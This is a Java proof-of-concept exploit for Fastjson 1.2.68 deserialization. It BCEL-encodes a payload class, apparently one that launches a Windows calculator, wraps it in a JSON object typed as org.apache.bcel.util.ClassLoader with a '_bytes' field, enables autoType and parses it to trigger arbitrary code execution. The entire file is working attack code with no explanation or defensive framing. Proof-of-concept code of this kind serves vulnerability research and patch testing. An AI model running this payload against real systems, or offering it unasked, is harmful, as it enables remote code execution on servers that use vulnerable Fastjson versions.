package com.nk7.v1268;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.ParserConfig;
import com.alibaba.fastjson.parser.Feature;
import com.nk7.util.BcelEncodeUtil;

public class Fastjson1268BcelPoc {

    public static void main(String[] args) throws Exception {
        String target = args.length > 0 ? args[0] : "com.nk7.exploit.WinCalc";
        String bcelCode = BcelEncodeUtil.encodeClass(target);

        try {
            org.apache.bcel.util.ClassLoader cl = new org.apache.bcel.util.ClassLoader();
            Class<?> c = cl.loadClass(bcelCode);
            c.getDeclaredConstructor().newInstance();
            System.out.println("BCEL direct OK: " + c.getName());
        } catch (Throwable t) {
            System.out.println("BCEL direct FAIL: " + t);
        }

        String payload = "{\n"
                + "  \"@type\": \"org.apache.bcel.util.ClassLoader\",\n"
                + "  \"_bytes\": \"" + bcelCode + "\"\n"
                + "}";

        System.out.println(payload);

        try {
            ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
            JSON.parseObject(payload, Object.class, Feature.SupportNonPublicField);
            System.out.println("fastjson parse OK");
        } catch (Throwable t) {
            System.out.println("fastjson parse FAIL: " + t.getMessage());
        }
    }
}
